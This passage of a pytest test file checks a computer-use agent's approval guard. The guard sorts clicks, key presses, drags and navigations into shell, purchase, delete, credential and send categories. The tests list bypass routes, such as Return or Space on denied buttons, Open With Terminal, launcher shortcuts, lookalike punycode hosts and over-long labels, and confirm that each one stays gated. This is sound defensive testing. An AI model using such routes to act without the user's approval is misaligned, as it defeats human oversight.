        ("http://example.com/x", True),  # downgrade
        ("https://example.com:8443/x", True),
    ],
)
def test_navigate_scheme_and_port_must_match(url: str, guarded: bool) -> None:
    category = _cat("navigate", {"url": url}, _browser("https://example.com/home"))
    assert (category is GuardCategory.SEND_SUBMIT) is guarded
    on_port = _browser("https://example.com:8443/")
    assert _cat("navigate", {"url": "https://example.com:8443/y"}, on_port) is None


def test_navigate_task_allow_scoped_to_scheme_host_port() -> None:
    state = _browser()
    guard = Guard()
    first = guard.check(plan("navigate", {"url": "https://evil.example/?a=1"}, state), state)
    guard.record(first, "task")
    for url, allowed in (
        ("https://EVIL.example/x", True),
        ("https://evil.example:443/x", True),
        ("https://evil.example:8080/x", False),
        ("http://evil.example/x", False),
    ):
        verdict = guard.check(plan("navigate", {"url": url}, state), state)
        assert verdict is not None and guard.is_preallowed(verdict) is allowed, url


@pytest.mark.parametrize("combo", ["space", "return", "keypad_enter"])
def test_denied_click_target_stays_denied_for_activation_keys(combo: str) -> None:
    clicked = screen(_window(), el(3, "AXButton", "Delete", (100.0, 100.0, 80.0, 24.0)))
    guard = Guard()
    verdict = guard.check(plan("click", {"element_id": 3}, clicked), clicked)
    guard.record(verdict, "deny")
    focused = screen(
        _window(), el(3, "AXButton", "Delete", (100.0, 100.0, 80.0, 24.0), focused=True)
    )
    again = guard.check(plan("key", {"combo": combo}, focused), focused)
    assert again is not None and guard.is_denied(again)


def test_lookalike_host_card_keeps_userinfo_and_port() -> None:
    url = f"https://u@ex{CYRILLIC_A}mple.com:8443/x"
    verdict = _verdict("navigate", {"url": url}, _browser())
    assert "https://u@xn--" in verdict.what and ":8443/x" in verdict.what


def test_lookalike_host_with_invalid_port_is_refused_before_the_guard() -> None:
    # Round 3 minor: validate_action rejects an invalid port, so the card can't drop it.
    from agent_host.computer_use.actions import InvalidAction

    with pytest.raises(InvalidAction):
        _verdict("navigate", {"url": f"https://ex{CYRILLIC_A}mple.com:99999/"}, _browser())


def test_host_that_idna_cannot_encode_is_shown_escaped() -> None:
    host = chr(0xE4) * 70 + ".com"  # a 70-character label is too long for IDNA
    verdict = _verdict("navigate", {"url": f"https://{host}/"}, _browser())
    assert verdict.category is GuardCategory.SEND_SUBMIT
    assert "\\xe4" in verdict.what and not verdict.allow_for_task_permitted


def test_unparseable_current_page_url_counts_as_another_host() -> None:
    page = _browser("https://example.com:99999/")
    assert _cat("navigate", {"url": "https://example.com/x"}, page) is GuardCategory.SEND_SUBMIT


# --- fix round 3 --------------------------------------------------------------------------


def _purchase_sheet(child: str, text: str = "Confirm your purchase of 100 Gems.") -> ScreenState:
    return screen(
        _window("Game", focused=True),
        el(2, "AXSheet", "", SHEET),
        el(3, "AXStaticText", text, (420.0, 220.0, 500.0, 40.0)),
        el(4, "AXButton", "", (800.0, 450.0, 120.0, 30.0)),
        el(8, "AXStaticText", child, (810.0, 455.0, 60.0, 20.0)),
        el(5, "AXButton", "Cancel", (650.0, 450.0, 120.0, 30.0)),
        app="Game", bundle="com.example.game",
    )


@pytest.mark.parametrize(
    "child, expected",
    [("$4.99", GuardCategory.PURCHASE), ("Buy", GuardCategory.PURCHASE),
     ("Send", GuardCategory.SEND_SUBMIT)],
)
def test_return_on_unlabelled_default_button_with_price_is_purchase(
    child: str, expected: GuardCategory
) -> None:
    state = _purchase_sheet(child)
    assert _cat("key", {"combo": "return"}, state) is expected
    verdict = _verdict("key", {"combo": "return"}, state)
    assert verdict.frame == (800.0, 450.0, 120.0, 30.0)  # the unlabelled default button


def _menu_state(item: Element, *, row_name: str = "setup.command", menu_bar: bool = False):
    row = Element(
        id=3, role="AXRow", subrole="", label=row_name, value="",
        frame=(0.0, 100.0, 1000.0, 20.0), enabled=True, focused=False, selected=True,
        secure=False, text_selection=None, actions=(),
    )
    extra = [el(5, "AXMenuBarItem", "File", (40.0, 0.0, 40.0, 22.0))] if menu_bar else []
    return screen(
        el(1, "AXWindow", "Finder", (0.0, 30.0, 1440.0, 870.0)),
        el(2, "AXOutline", "", (0.0, 80.0, 1000.0, 700.0)), row, *extra,
        el(6, "AXMenu", "", (500.0, 300.0, 250.0, 200.0)), item,
        app="Finder", bundle="com.apple.finder",
    )


def _menu_item(label: str, *, focused: bool = False, selected: bool = False) -> Element:
    return Element(
        id=7, role="AXMenuItem", subrole="", label=label, value="",
        frame=(500.0, 300.0, 250.0, 20.0), enabled=True, focused=focused, selected=selected,
        secure=False, text_selection=None, actions=(),
    )


@pytest.mark.parametrize("combo", ["return", "enter", "keypad_enter"])
@pytest.mark.parametrize("menu_bar", [False, True])
def test_return_on_highlighted_open_menu_item_is_shell(combo: str, menu_bar: bool) -> None:
    state = _menu_state(_menu_item("Open", selected=True), menu_bar=menu_bar)
    assert _cat("key", {"combo": combo}, state) is GuardCategory.SHELL
    document = _menu_state(_menu_item("Open", selected=True), row_name="notes.txt")
    # Not SHELL (nothing focused, so Return keeps its SEND_SUBMIT rule).
    assert _cat("key", {"combo": combo}, document) is not GuardCategory.SHELL


def test_space_on_focused_open_item_is_shell() -> None:
    state = _menu_state(_menu_item(f"Open With{ELLIPSIS}", focused=True))
    assert _cat("key", {"combo": "space"}, state) is GuardCategory.SHELL


@pytest.mark.parametrize("app", ["Terminal", "iTerm", "Script Editor", "Automator", "Warp"])
def test_open_with_terminal_any_file_is_shell(app: str) -> None:
    def state(*, highlighted: bool) -> ScreenState:
        runner = Element(
            id=10, role="AXMenuItem", subrole="", label=app, value="",
            frame=(750.0, 320.0, 200.0, 20.0), enabled=True, focused=False,
            selected=highlighted, secure=False, text_selection=None, actions=(),
        )
        # No extension: any file opened with a terminal or script runner runs.
        base = _menu_state(
            el(8, "AXMenuItem", "Open With", (500.0, 320.0, 250.0, 20.0)), row_name="setup"
        )
        submenu = el(9, "AXMenu", "", (750.0, 320.0, 200.0, 100.0))
        return ScreenState(**{**base.__dict__, "elements": base.elements + (submenu, runner)})

    assert _cat("click", {"element_id": 10}, state(highlighted=False)) is GuardCategory.SHELL
    assert _cat("key", {"combo": "return"}, state(highlighted=True)) is GuardCategory.SHELL


def test_open_with_a_viewer_on_a_plain_file_is_not_shell() -> None:
    base = _menu_state(el(8, "AXMenuItem", "Open With", (500.0, 320.0, 250.0, 20.0)),
                       row_name="notes.txt")
    viewer = el(10, "AXMenuItem", "Preview", (750.0, 320.0, 200.0, 20.0))
    state = ScreenState(**{**base.__dict__, "elements": base.elements + (
        el(9, "AXMenu", "", (750.0, 320.0, 200.0, 100.0)), viewer)})
    assert _cat("click", {"element_id": 10}, state) is None


def test_label_under_identical_wrapper_stack_is_found() -> None:
    wrappers = [el(10 + i, "AXGroup", "", (20.0, 20.0, 300.0, 300.0)) for i in range(6)]
    state = screen(
        _window(), el(2, "AXGroup", "", (0.0, 0.0, 500.0, 500.0)), *wrappers,
        el(30, "AXStaticText", "Delete account", (40.0, 40.0, 100.0, 20.0)),
    )
    assert _cat("click", {"element_id": 2}, state, intent="open it") is GuardCategory.DELETE


def test_partially_overlapping_frames_add_no_depth() -> None:
    overlaps = [el(10 + i, "AXGroup", "", (30.0 + i, 30.0 + i, 300.0, 300.0)) for i in range(5)]
    state = screen(
        _window(), el(2, "AXGroup", "", (0.0, 0.0, 500.0, 500.0)), *overlaps,
        el(30, "AXStaticText", "Delete account", (40.0, 40.0, 100.0, 20.0)),
    )
    assert _cat("click", {"element_id": 2}, state, intent="open it") is GuardCategory.DELETE


@pytest.mark.parametrize("role", ["AXButton", "AXLink", "AXMenuItem", "AXCheckBox",
                                  "AXRadioButton", "AXCell", "AXPopUpButton"])
def test_unlabelled_button_scans_all_depths(role: str) -> None:
    nested = [
        el(10 + i, "AXGroup", "", (10.0 * i, 10.0 * i, 800.0 - 20 * i, 800.0 - 20 * i))
        for i in range(1, 7)
    ]
    state = screen(
        _window(), el(2, role, "", (0.0, 0.0, 800.0, 800.0)), *nested,
        el(30, "AXStaticText", "Delete", (100.0, 100.0, 50.0, 20.0)),
    )
    assert _cat("click", {"element_id": 2}, state, intent="open it") is GuardCategory.DELETE


def test_task_allow_click_does_not_cover_cmd_return() -> None:
    clicked = screen(_window(), el(3, "AXButton", "Send", (100.0, 100.0, 80.0, 24.0)))
    focused = screen(_window(), el(3, "AXButton", "Send", (100.0, 100.0, 80.0, 24.0),
                                   focused=True))
    guard = Guard()
    guard.record(guard.check(plan("click", {"element_id": 3}, clicked), clicked), "task")
    for combo in ("cmd+return", "space", "return"):
        verdict = guard.check(plan("key", {"combo": combo}, focused), focused)
        assert verdict is not None and not guard.is_preallowed(verdict), combo
    other = Guard()
    keyed = other.check(plan("key", {"combo": "cmd+return"}, focused), focused)
    other.record(keyed, "task")
    click = other.check(plan("click", {"element_id": 3}, clicked), clicked)
    assert not other.is_preallowed(click)


def test_denied_button_refused_for_bare_space_only() -> None:
    clicked = screen(_window(), el(3, "AXButton", "Delete", (100.0, 100.0, 80.0, 24.0)))
    focused = screen(_window(), el(3, "AXButton", "Delete", (100.0, 100.0, 80.0, 24.0),
                                   focused=True))
    guard = Guard()
    guard.record(guard.check(plan("click", {"element_id": 3}, clicked), clicked), "deny")
    for combo, denied in (("space", True), ("return", True), ("keypad_enter", True),
                          ("shift+space", False), ("cmd+return", False)):
        verdict = guard.check(plan("key", {"combo": combo}, focused), focused)
        assert verdict is not None and guard.is_denied(verdict) is denied, combo


def test_web_area_return_not_collapsed() -> None:
    page = el(3, "AXWebArea", "Order checkout", (0.0, 80.0, 1440.0, 800.0))
    focused_page = el(3, "AXWebArea", "Order checkout", (0.0, 80.0, 1440.0, 800.0), focused=True)
    clicked = screen(_window(), page, url=WEB_SHOP, bundle="com.google.Chrome")
    focused = screen(_window(), focused_page, url=WEB_SHOP, bundle="com.google.Chrome")
    guard = Guard()
    click = guard.check(plan("click", {"element_id": 3}, clicked), clicked)
    assert click is not None
    guard.record(click, "deny")
    verdict = guard.check(plan("key", {"combo": "return"}, focused), focused)
    assert verdict is not None and "|return" in verdict.target_key
    assert not guard.is_denied(verdict)


LAUNCHERS = [
    "com.apple.Spotlight", "com.runningwithcrayons.Alfred",
    "com.runningwithcrayons.Alfred-Preferences", "com.raycast.macos", "at.obdev.LaunchBar",
]


@pytest.mark.parametrize("bundle", LAUNCHERS)
@pytest.mark.parametrize("combo", ["return", "enter", "keypad_enter", "cmd+return"])
def test_return_in_spotlight_is_shell_allow_once(bundle: str, combo: str) -> None:
    field = el(2, "AXTextField", "Search", (400.0, 200.0, 600.0, 40.0), focused=True,
               value="setup")
    state = screen(el(1, "AXWindow", "Launcher", (400.0, 180.0, 640.0, 400.0)), field,
                   bundle=bundle)
    verdict = _verdict("key", {"combo": combo}, state)
    assert verdict is not None and verdict.category is GuardCategory.SHELL
    assert not verdict.allow_for_task_permitted


def test_return_in_systemuiserver_spotlight_field_is_shell() -> None:
    field = el(2, "AXTextField", "Spotlight Search", (400.0, 200.0, 600.0, 40.0), focused=True)
    state = screen(field, bundle="com.apple.systemuiserver")
    assert _cat("key", {"combo": "return"}, state) is GuardCategory.SHELL
    other = screen(el(2, "AXTextField", "Name", focused=True), bundle="com.apple.systemuiserver")
    assert _cat("key", {"combo": "return"}, other) is not GuardCategory.SHELL


@pytest.mark.parametrize("combo", ["cmd+option+o", "cmd+option+down", "cmd+shift+down"])
def test_open_keys_with_extra_modifiers_are_shell(combo: str) -> None:
    state = _menu_state(_menu_item("Copy"))
    assert _cat("key", {"combo": combo}, state) is GuardCategory.SHELL


@pytest.mark.parametrize("combo", ["option+s", "option+shift+a"])
def test_option_printable_with_secure_on_screen_is_credential(combo: str) -> None:
    assert _cat("key", {"combo": combo}, _secure_on_screen()) is GuardCategory.CREDENTIAL


@pytest.mark.parametrize("ch", [0x00DF, 0x03C2])
def test_idna2008_deviation_host_card_shows_unicode_first(ch: int) -> None:
    host = f"fa{chr(ch)}book.com"
    verdict = _verdict("navigate", {"url": f"https://{host}/"}, _browser())
    assert verdict.category is GuardCategory.SEND_SUBMIT
    assert verdict.what == f"Open web address https://{host}/"
    assert "xn--" not in verdict.what and "lookalike characters" in verdict.why
    assert not verdict.allow_for_task_permitted


def test_denied_dialog_button_stays_denied_for_bare_return() -> None:
    def sheet(*, focus_delete: bool) -> ScreenState:
        return screen(
            _window(), el(2, "AXSheet", "", SHEET),
            el(3, "AXStaticText", "Delete this? This can't be undone.", (420.0, 220.0, 500.0, 40.0)),
            el(4, "AXButton", "Delete", (800.0, 450.0, 120.0, 30.0), focused=focus_delete),
            el(5, "AXButton", "Cancel", (650.0, 450.0, 120.0, 30.0)),
        )

    guard = Guard()
    state = sheet(focus_delete=True)
    guard.record(guard.check(plan("click", {"element_id": 4}, state), state), "deny")
    for combo, denied in (("return", True), ("keypad_enter", True), ("cmd+return", False)):
        verdict = guard.check(plan("key", {"combo": combo}, state), state)
        assert verdict is not None and guard.is_denied(verdict) is denied, combo
        assert "|dialog|" in verdict.target_key  # the task key keeps the dialog form


# --- fix round 4 --------------------------------------------------------------------------

EM_DASH = chr(0x2014)


def _open_with_state(label: str) -> ScreenState:
    runner = Element(
        id=10, role="AXMenuItem", subrole="", label=label, value="",
        frame=(750.0, 320.0, 200.0, 20.0), enabled=True, focused=False, selected=True,
        secure=False, text_selection=None, actions=(),
    )
    base = _menu_state(
        el(8, "AXMenuItem", "Open With", (500.0, 320.0, 250.0, 20.0)), row_name="setup"
    )
    submenu = el(9, "AXMenu", "", (750.0, 320.0, 200.0, 100.0))
    return ScreenState(**{**base.__dict__, "elements": base.elements + (submenu, runner)})


@pytest.mark.parametrize(
    "label",
    ["Terminal (default)", "Terminal.app (default)", "Script Editor (default)",
     "iTerm (default)", "iTerm 2", f"Terminal {EM_DASH} default", "Python Launcher",
     "Python Launcher 3", "Warp.app"],
)
def test_open_with_terminal_default_label_is_shell(label: str) -> None:
    state = _open_with_state(label)
    assert _cat("click", {"element_id": 10}, state) is GuardCategory.SHELL
    assert _cat("key", {"combo": "return"}, state) is GuardCategory.SHELL


@pytest.mark.parametrize("label", ["Terminal (2.14)", "Automator (2.10)", "iTerm 3.5.2"])
def test_open_with_versioned_runner_is_shell_not_purchase(label: str) -> None:
    verdict = _verdict("click", {"element_id": 10}, _open_with_state(label))
    assert verdict.category is GuardCategory.SHELL
    # The version number is not read as a price inside Open With.
    from agent_host.computer_use.guard import _Classifier

    state = _open_with_state(label)
    action = plan("click", {"element_id": 10}, state)
    assert GuardCategory.PURCHASE not in _Classifier(action, state)._classify_click()


def test_viewer_in_open_with_is_not_a_runner() -> None:
    assert _cat("click", {"element_id": 10}, _open_with_state("Preview (default)")) is None
    # Round 5: only a runner's bare version is exempt from the price rule, so a
    # non-runner entry with a version-like number is read as a price (fail closed).
    assert _cat("click", {"element_id": 10}, _open_with_state("TextEdit (1.19)")) is (
        GuardCategory.PURCHASE
    )


def test_denial_withdraws_task_allowance_for_collapsed_key() -> None:
    focused = screen(_window(), el(3, "AXButton", "Send", (100.0, 100.0, 80.0, 24.0),
                                   focused=True))
    clicked = screen(_window(), el(3, "AXButton", "Send", (100.0, 100.0, 80.0, 24.0)))
    guard = Guard()
    click = guard.check(plan("click", {"element_id": 3}, clicked), clicked)
    guard.record(click, "task")
    assert guard.is_preallowed(click)
    space = guard.check(plan("key", {"combo": "space"}, focused), focused)
    assert space.deny_key == click.target_key
    guard.record(space, "deny")  # denying Space on the button denies the button
    assert not guard.is_preallowed(click) and guard.is_denied(click)


def _cpu_seconds(work, runs: int = 5) -> float:
    """The work's own CPU time, the fastest of ``runs``. A performance gate measured on the wall
    clock fails whenever a loaded machine doesn't schedule the thread; CPU time counts only the
    work, so the gate's real bound (200 ms) holds on any machine."""
    import time

    best = float("inf")
    for _ in range(runs):
        start = time.thread_time()
        work()
        best = min(best, time.thread_time() - start)
    return best


def test_guard_check_600_nested_elements_under_200ms() -> None:

    nested = [
        el(10 + i, "AXGroup", "", (i * 0.5, i * 0.5, 1400.0 - i, 880.0 - i)) for i in range(598)
    ]
    state = screen(
        el(1, "AXWindow", "Page", WIN), *nested,
        el(900, "AXStaticText", "Delete account", (400.0, 400.0, 50.0, 10.0)),
        url="https://x.example/", bundle="com.google.Chrome",
    )
    action = plan("click", {"element_id": 10}, state)
    elapsed = _cpu_seconds(lambda: Guard().check(action, state))
    assert elapsed < 0.2, f"{elapsed:.3f}s of CPU per check"


def _launcher(bundle: str, *rows: Element) -> ScreenState:
    return screen(
        el(1, "AXWindow", "Launcher", (400.0, 180.0, 640.0, 400.0)),
        el(2, "AXTextField", "Search", (400.0, 200.0, 600.0, 40.0), focused=True, value="set"),
        el(3, "AXList", "Results", (400.0, 250.0, 600.0, 300.0)), *rows, bundle=bundle,
    )


@pytest.mark.parametrize("bundle", LAUNCHERS)
def test_launcher_number_shortcuts_and_result_clicks_are_shell(bundle: str) -> None:
    rows = (
        el(4, "AXRow", "setup.py", (400.0, 250.0, 600.0, 30.0)),
        el(5, "AXCell", "Notes", (400.0, 280.0, 600.0, 30.0)),
        el(6, "AXStaticText", "Calculator", (410.0, 315.0, 100.0, 20.0)),
    )
    state = _launcher(bundle, *rows)
    for n in range(1, 10):
        verdict = _verdict("key", {"combo": f"cmd+{n}"}, state)
        assert verdict.category is GuardCategory.SHELL and not verdict.allow_for_task_permitted
    for element_id in (4, 5, 6):
        assert _cat("click", {"element_id": element_id}, state) is GuardCategory.SHELL


def test_py_file_is_not_executable_outside_launcher_contexts() -> None:
    state = screen(
        _window(), el(2, "AXOutline", "", (0.0, 0.0, 800.0, 800.0)),
        el(3, "AXRow", "script.py", (0.0, 100.0, 800.0, 20.0)), bundle="com.apple.finder",
    )
    assert _cat("double_click", {"element_id": 3}, state) is None


def test_ascii_punycode_host_is_treated_as_lookalike() -> None:
    url = "https://xn--exmple-cua.com/login"
    verdict = _verdict("navigate", {"url": url}, _browser())
    assert verdict.category is GuardCategory.SEND_SUBMIT
    assert "lookalike characters" in verdict.why
    assert not verdict.allow_for_task_permitted
    assert f"(ex{chr(0xE4)}mple.com)" in verdict.what
    broken = _verdict("navigate", {"url": "https://xn--zz.com/"}, _browser())
    assert "lookalike characters" in broken.why and not broken.allow_for_task_permitted
    plain = _verdict("navigate", {"url": "https://example.org/"}, _browser())
    assert plain.allow_for_task_permitted and "lookalike" not in plain.why


def test_key_target_key_uses_canonical_combo() -> None:
    state = screen(
        _window(), el(3, "AXTextArea", "Message", focused=True),
        bundle="com.google.Chrome", url="https://chat.example/",
    )
    guard = Guard()
    first = guard.check(plan("key", {"combo": "shift+cmd+return"}, state), state)
    assert first is not None and "cmd+shift+return" in first.target_key
    guard.record(first, "deny")
    again = guard.check(plan("key", {"combo": "Command+Shift+Enter"}, state), state)
    assert again is not None and guard.is_denied(again)


# --- fix round 5 --------------------------------------------------------------------------


@pytest.mark.parametrize("label", ["$4.99", "Unlock Pro ($4.99)", "AED 120", "Terminal ($4.99)"])
@pytest.mark.parametrize("with_menus", [True, False])
def test_priced_menu_item_near_open_with_is_still_purchase(label: str, with_menus: bool) -> None:
    state = _open_with_state(label)
    if not with_menus:  # no AXMenu at all: the loosest "Open With submenu" case
        state = ScreenState(**{**state.__dict__, "elements": tuple(
            e for e in state.elements if e.role != "AXMenu")})
    assert _cat("click", {"element_id": 10}, state) in (
        GuardCategory.PURCHASE, GuardCategory.SHELL
    )
    from agent_host.computer_use.guard import _Classifier

    action = plan("click", {"element_id": 10}, state)
    assert GuardCategory.PURCHASE in _Classifier(action, state)._classify_click()


def test_runner_version_not_purchase() -> None:
    from agent_host.computer_use.guard import _Classifier

    state = _open_with_state("Terminal (2.14)")
    action = plan("click", {"element_id": 10}, state)
    found = _Classifier(action, state)._classify_click()
    assert GuardCategory.SHELL in found and GuardCategory.PURCHASE not in found
    # A bare version on a NON-runner menu item near Open With is still read as a price.
    other = _Classifier(plan("click", {"element_id": 10}, _open_with_state("Gems 4.99")),
                        _open_with_state("Gems 4.99"))._classify_click()
    assert GuardCategory.PURCHASE in other


@pytest.mark.parametrize(
    "label",
    # Ruling 82: just under the 20,000-scalar cap, matched in FULL.
    ["1 " * 9_999 + "1", "Terminal" + " 1" * 9_995, "(" * 19_999, "a" * 19_999],
)
def test_huge_label_classifies_fast(label: str) -> None:
    assert len(label) < 20_000

    state = _open_with_state(label)
    action = plan("click", {"element_id": 10}, state)
    elapsed = _cpu_seconds(lambda: Guard().check(action, state))
    assert elapsed < 0.2, f"{elapsed:.3f}s of CPU per check"


def test_huge_label_keeps_its_end_for_extension_rules() -> None:
    state = screen(
        _window(), el(2, "AXOutline", "", (0.0, 0.0, 800.0, 800.0)),
        el(3, "AXRow", "a" * 19_000 + ".command", (0.0, 100.0, 800.0, 20.0)),
        bundle="com.apple.finder",
    )
    assert _cat("double_click", {"element_id": 3}, state) is GuardCategory.SHELL
    long_delete = screen(_window(), el(3, "AXButton", "Delete " + "x" * 19_000))
    assert _cat("click", {"element_id": 3}, long_delete) is GuardCategory.DELETE


@pytest.mark.parametrize(
    "url", ["https://ex%C3%A4mple.com/", "https://%78n--exmple-cua.com/"]
)
def test_percent_encoded_lookalike_host(url: str) -> None:
    verdict = _verdict("navigate", {"url": url}, _browser())
    assert verdict is not None and verdict.category is GuardCategory.SEND_SUBMIT
    assert "lookalike characters" in verdict.why
    assert not verdict.allow_for_task_permitted
    assert f"(ex{chr(0xE4)}mple.com)" in verdict.what


# --- Ruling 82: full-text matching under a hard cap --------------------------------------

TOO_LONG_WHY = "Content too long to check " + chr(0x2014) + " review it yourself"


def test_keyword_in_middle_of_long_label_is_found() -> None:
    label = "x" * 600 + " Delete " + "y" * 892
    assert len(label) == 1500 and label.index("Delete") == 601
    state = screen(_window(), el(3, "AXButton", label))
    assert _cat("click", {"element_id": 3}, state) is GuardCategory.DELETE


@pytest.mark.parametrize("where", ["label", "value elsewhere", "typed text", "intent"])
def test_over_cap_content_is_guarded_allow_once(where: str) -> None:
    huge = "a" * 20_001
    elements = [_window(), el(3, "AXButton", "Open"),
                el(4, "AXTextField", "Password", (10.0, 10.0, 50.0, 20.0),
                   subrole="AXSecureTextField", secure=True)]
    name, args, intent = "click", {"element_id": 3}, ""
    if where == "label":
        elements[1] = el(3, "AXButton", huge)
    elif where == "value elsewhere":
        elements.append(el(5, "AXStaticText", "", (500.0, 500.0, 50.0, 20.0), value=huge))
    elif where == "typed text":
        name, args = "type_text", {"element_id": 4, "text": "s3cret" + huge, "mode": "insert"}
    else:
        intent = huge
    state = screen(*elements)
    if where == "typed text":
        # Validation now caps typed text at 10 000 UTF-16 units (Ruling 66); the guard's
        # over-cap rule stays as defence in depth, checked on a hand-built action.
        verdict = Guard().check(PlannedAction(name=name, args=args, intent="x"), state)
    else:
        verdict = _verdict(name, args, state, intent=intent)
    assert verdict is not None and verdict.category is GuardCategory.SEND_SUBMIT
    assert not verdict.allow_for_task_permitted and "task" not in verdict.buttons
    assert verdict.why == TOO_LONG_WHY
    assert len(verdict.what) < 1_000
    assert "s3cret" not in verdict.what + verdict.full_what + verdict.target_key


def test_over_cap_does_not_soften_run_shell() -> None:
    state = screen(_window(), el(3, "AXButton", "a" * 20_001))
    verdict = _verdict("run_shell", {"command": "ls"}, state)
    assert verdict.category is GuardCategory.SHELL


def test_over_cap_verdicts_are_keyed_by_their_content() -> None:
    first = _verdict("click", {"element_id": 3}, screen(_window(), el(3, "AXButton", "a" * 20_001)))
    second = _verdict("click", {"element_id": 3}, screen(_window(), el(3, "AXButton", "b" * 20_001)))
    assert first.target_key != second.target_key
    assert len(first.target_key) < 200


# --- final follow-up ----------------------------------------------------------------------


@pytest.mark.parametrize(
    "host", ["%58n--exmple-cua.com", "%58N--exmple-cua.com", "x%4E--exmple-cua.com",
             "%58%4E--exmple-cua.com", "a.%58n--exmple-cua.com"],
)
def test_percent_encoded_uppercase_xn_prefix_is_lookalike(host: str) -> None:
    verdict = _verdict("navigate", {"url": f"https://{host}/"}, _browser())
    assert verdict is not None and verdict.category is GuardCategory.SEND_SUBMIT
    assert "lookalike characters" in verdict.why
    assert not verdict.allow_for_task_permitted
    assert f"ex{chr(0xE4)}mple.com)" in verdict.what


_MORE_CURRENCY_SYMBOLS = [chr(c) for c in (
    0x20B9, 0x0E3F, 0x20A9, 0x20BA, 0x20BD, 0x20A6, 0x20B1, 0x20AB, 0x20AA, 0x5143, 0x5186,
    0xFDFC,
)]


@pytest.mark.parametrize(
    "label",
    [f"{sym}199" for sym in _MORE_CURRENCY_SYMBOLS]
    + [f"199 {sym}" for sym in _MORE_CURRENCY_SYMBOLS]
    + [f"{code} 120" for code in ("INR", "THB", "KRW", "JPY", "CNY", "RUB", "TRY", "QAR",
                                   "KWD", "BHD", "OMR", "PKR")]
    + ["120 JPY", "Rs 499", "Rs. 499", "Rs499", f"Unlock Pro ({chr(0x20B9)}199)", "AED 120"],
)
def test_more_currencies_are_purchase(label: str) -> None:
    state = screen(_window(), el(3, "AXButton", label), url=WEB_SHOP, bundle="com.google.Chrome")
    assert _cat("click", {"element_id": 3}, state) is GuardCategory.PURCHASE


@pytest.mark.parametrize("label", ["Errors 404", "Inbox 120", "Trying 2 options"])
def test_currency_codes_need_a_word_boundary(label: str) -> None:
    state = screen(_window(), el(3, "AXButton", label), url=WEB_SHOP, bundle="com.google.Chrome")
    assert _cat("click", {"element_id": 3}, state) is not GuardCategory.PURCHASE


# --- Ruling 97: no "Allow for this task" on a container ------------------------------------


def _web(*extra: Element) -> ScreenState:
    return screen(el(1, "AXWebArea", "Page", (0.0, 80.0, 1440.0, 820.0)),
                  el(5, "AXButton", "Send", (560.0, 380.0, 120.0, 40.0)), *extra,
                  app="Google Chrome", bundle="com.google.Chrome", url="https://ex.com/")


def test_container_target_verdict_is_not_task_allowable() -> None:
    from agent_host.computer_use.screen_state import is_container

    big = el(6, "AXList", "Send queue", (0.0, 80.0, 1000.0, 600.0))  # 46% of the screen
    state = _web(big)
    assert is_container(state.element(1), state) and is_container(big, state)
    assert not is_container(state.element(5), state)
    for args in (
        {"x": 100, "y": 800, "why_coordinates": "blank page"},  # a point on the web area
        {"element_id": 1},
        {"element_id": 6},  # not a container role, but covers >= 25% of the window
    ):
        action = validate_action("click", {"intent": "send the message", **args}, state)
        guard = Guard()
        verdict = guard.check(action, state)
        assert verdict is not None and verdict.category is GuardCategory.SEND_SUBMIT, args
        assert verdict.allow_for_task_permitted is False, args
        assert "task" not in verdict.buttons
        with pytest.raises(ValueError):
            guard.record(verdict, "task")
        assert not guard.is_preallowed(verdict)


def test_task_allow_on_button_still_works() -> None:
    state = _web()
    guard = Guard()
    action = validate_action("click", {"intent": "send", "element_id": 5}, state)
    verdict = guard.check(action, state)
    assert verdict is not None and verdict.allow_for_task_permitted is True
    assert verdict.buttons[-1] == "task"
    guard.record(verdict, "task")
    again = guard.check(validate_action("click", {"intent": "send it", "element_id": 5}, state),
                        state)
    assert again is not None and guard.is_preallowed(again)


def _trash_drop(role: str, frame: tuple[float, float, float, float]) -> ScreenState:
    return screen(el(1, "AXCell", "Report.pdf", (100.0, 100.0, 60.0, 60.0)),
                  el(2, role, "Trash", frame), app="Finder", bundle="com.apple.finder")


def test_delete_drag_onto_container_destination_not_task_allowable(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # A DELETE drag is keyed on its drop destination: the container check must look at
    # that same element, not the (named, small) drag source.
    cases = [("AXGroup", (500.0, 100.0, 300.0, 300.0)),   # container role
             ("AXList", (500.0, 100.0, 900.0, 700.0))]    # covers >= 25% of the window
    for role, frame in cases:
        state = _trash_drop(role, frame)
        for args in ({"element_id": 1, "to_element_id": 2},
                     {"element_id": 1, "to_x": frame[0] + 10, "to_y": frame[1] + 10, **WHY}):
            action = validate_action("drag", {"intent": "x", **args}, state)
            classifier = guard_module._Classifier(action, state)
            assert classifier._keyed_element(GuardCategory.DELETE) is state.element(2)
            verdict = Guard().check(action, state)
            assert verdict is not None and verdict.category is GuardCategory.DELETE
            assert verdict.target_key.startswith(f"delete|com.apple.finder|{role}|")
            assert not verdict.allow_for_task_permitted  # DELETE is never task-scoped
            # Even if DELETE were task-scoped, a container destination never is (R97).
            with monkeypatch.context() as m:
                m.setattr(GuardVerdict, "permits_task", staticmethod(lambda c: True))
                widened = Guard().check(action, state)
                assert widened is not None and not widened.allow_for_task_permitted, role


def test_delete_drag_onto_named_trash_still_task_allowable_if_category_permits(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    state = _trash_drop("AXDockItem", (1300.0, 850.0, 50.0, 50.0))
    action = validate_action("drag", {"intent": "x", "element_id": 1, "to_element_id": 2}, state)
    verdict = Guard().check(action, state)
    assert verdict is not None and verdict.category is GuardCategory.DELETE
    # DELETE is never task-allowable today ...
    assert not verdict.allow_for_task_permitted and "task" not in verdict.buttons
    # ... and the container rule alone does not block a named Dock Trash.
    monkeypatch.setattr(GuardVerdict, "permits_task", staticmethod(lambda c: True))
    widened = Guard().check(action, state)
    assert widened is not None and widened.allow_for_task_permitted


# --- Task 7 fix round 5 (P2: one fail-closed container predicate) ---------------------------


def test_large_table_is_container_without_axwindow() -> None:
    from agent_host.computer_use.screen_state import is_container

    # p3: a "Send" table at 31% of a 900x700 window; with no AXWindow listed.
    table = el(9, "AXTable", "Send", (100.0, 100.0, 640.0, 500.0))
    for state in (screen(table, url="https://m.example/"),
                  screen(el(1, "AXWindow", "Mail", (0.0, 0.0, 900.0, 700.0)), table,
                         url="https://m.example/")):
        assert is_container(table, state)
        action = validate_action("click", {"intent": "send the message", "x": 120, "y": 110,
                                           **WHY}, state)
        verdict = Guard().check(action, state)
        assert verdict is not None and not verdict.allow_for_task_permitted
    # Not a container role, no AXWindow: the window is the elements' bounding box (never
    # the screen size, which would let a big element slip under 25%).
    cell = el(9, "AXCell", "Send", (100.0, 100.0, 640.0, 500.0))
